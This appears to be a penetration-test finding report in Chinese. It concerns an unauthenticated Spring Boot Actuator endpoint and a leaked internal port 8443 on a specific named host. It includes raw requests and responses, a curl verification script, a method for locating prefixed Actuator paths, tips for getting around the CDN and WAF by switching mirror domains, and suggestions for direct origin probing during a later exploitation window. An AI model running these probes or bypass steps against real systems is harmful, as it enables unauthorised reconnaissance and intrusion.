# notify-asia.2133bet.link /notify/actuator 匿名可读 → Actuator v3 索引 + 后端真实端口 8443 泄露

## 结论 / 影响边界

- 零凭据可读 Spring Boot Actuator v3 索引，`_links.self.href` 明文回吐后端真实监听端口 `:8443`。
- 同前缀 `/notify/actuator/health` 匿名可读，返回 `{"status":"UP"}`，可作为无成本的存活/状态监测探针。
- 影响边界：**仅索引 + health + 内部端口泄露**。`env / info / metrics / mappings / beans / configprops / loggers / threaddump / heapdump / prometheus` 全部 404，不构成配置或内存泄漏，不要夸大。
- 价值：验证 CloudFront 前端只暴露 443 的假设不成立——回源链路上存在 `:8443` 的 Spring Boot 源站，可作为后续直连探测（绕过 CDN 边界）的入口。

## 前置条件

- 无需任何凭据 / token / Cookie。
- 能访问 `<通知子域>` 的 443（CloudFront 前置，动态路径会打到源站）。
- 后端形态：Spring Boot 3.x + Actuator v3，且 Actuator 挂在**业务前缀** `/notify/actuator`，不是根 `/actuator`。同族站群常见 `notify-asia` / `notify-eu` 这类回调通知子域。

## 复现请求

### 1) 主判据 —— Actuator 索引

```http
GET /notify/actuator HTTP/1.1
Host: notify-asia.2133bet.link
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```

```http
HTTP/1.1 200
Content-Type: application/vnd.spring-boot.actuator.v3+json
X-Cache: Miss from cloudfront

{"_links":{"self":{"href":"http://notify-asia.2133bet.link:8443/notify/actuator","templated":false},"health":{"href":"http://notify-asia.2133bet.link:8443/notify/actuator/health","templated":false},"health-path":{"href":"http://notify-asia.2133bet.link:8443/notify/actuator/health/{*path}","templated":true}}}
```

判据三件套，必须同时成立：

1. `HTTP/1.1 200`；
2. `Content-Type: application/vnd.spring-boot.actuator.v3+json`；
3. body 为 `_links` JSON，且 `_links.self.href` 中出现 `http://<host>:8443/...`（端口泄露的直接证据）。

### 2) health 探针

```http
GET /notify/actuator/health HTTP/1.1
Host: notify-asia.2133bet.link
```

```http
HTTP/1.1 200

{"status":"UP"}
```

### 3) 阴性对照（必做）

```
GET /notify/zzz-neg    -> 404 / 44B  {"verify":{"sign":"404","desc":"not found"}}   # 应用级 404，说明 /notify 是真实挂载的应用路由
GET /callback/zzz-neg  -> 404 / 555B                                               # nginx 原生 404，用于区分层级
```

若 `/notify/zzz-neg` 与 `/notify/actuator` 返回同一形态的兜底页，则 actuator 判定无效。

### 4) 边界确认（排除夸大）

```
/notify/actuator/env
/notify/actuator/info
/notify/actuator/metrics
/notify/actuator/mappings
/notify/actuator/beans
/notify/actuator/configprops
/notify/actuator/loggers
/notify/actuator/prometheus
```

本目标全部 `404 / 44B`。全部 404 属**正常**（仅 health 暴露），此时只报「管理端点暴露 + 端口泄露」。

## 一键复核脚本

```bash
H=https://notify-asia.2133bet.link
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -D- -A "$UA" --noproxy '*' "$H/notify/actuator"
curl -sS -A "$UA" --noproxy '*' "$H/notify/actuator/health"; echo
# 阴性对照
for p in /notify/zzz-neg /callback/zzz-neg; do
  curl -sS -o /dev/null -w "$p %{http_code} %{size_download}\n" -A "$UA" --noproxy '*' "$H$p"
done
```

## 发现思路（怎么找到这个前缀）

1. 该家族前端为静态托管（S3/CloudFront），API 与通知服务在独立域；从静态站 JS 常量、`/7000-code/releases/**` 发布产物、以及镜像域清单里捞 `notify-*` / `callback-*` 子域。
2. Actuator 常被 `server.servlet.context-path` 或网关 `StripPrefix` 包在业务前缀下，**不要只打根 `/actuator`**。拿 notify/callback 的 URL 前缀（`/notify`、`/callback`、`/api/xxx`）拼 `/actuator` 逐个试。
3. 先做正控（已知存在的 `/notify/...` 业务路由）确认 CDN 会回源，再做 404 形态差分，最后才判阴性。

## 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 根 `/actuator` 404 或返回 SPA/兜底页 | Actuator 在业务前缀下；从前端 bundle / 镜像域命名反推 `/notify`、`/callback` 等前缀再拼 |
| `HTTP 000` / TLS EOF / body 被改写 | 走了本地或平台代理 → 全程 `curl --noproxy '*'` 直连，先做正控 |
| `X-Cache: Hit` 且内容陈旧 | CDN 缓存 → 加 `Cache-Control: no-cache`，或换同族镜像域复测 |
| `403` / `429` / CloudFront 错误页 | 命中 CDN/WAF 而非源站 → 退避、换镜像域；**不要据此判负** |
| 200 但 body 不是 `_links` JSON | 是 SPA 兜底页 → 看 `Content-Type` 与 body 长度，别只看状态码 |
| `health` 200 但为 `{"status":"DOWN"}` | 端点确实暴露；状态值不影响「未授权可读」的成立 |

## 后续可延伸

- 已拿到 `:8443` 明文端口 → 可直接对 `http://<host>:8443/...` 做直连探测，验证是否绕过 CDN 边界（注意：可能仅内网可达，先做连通性判断再下结论）。
- health 端点可用于后续利用窗口期的无成本存活监测（不产生业务日志噪声）。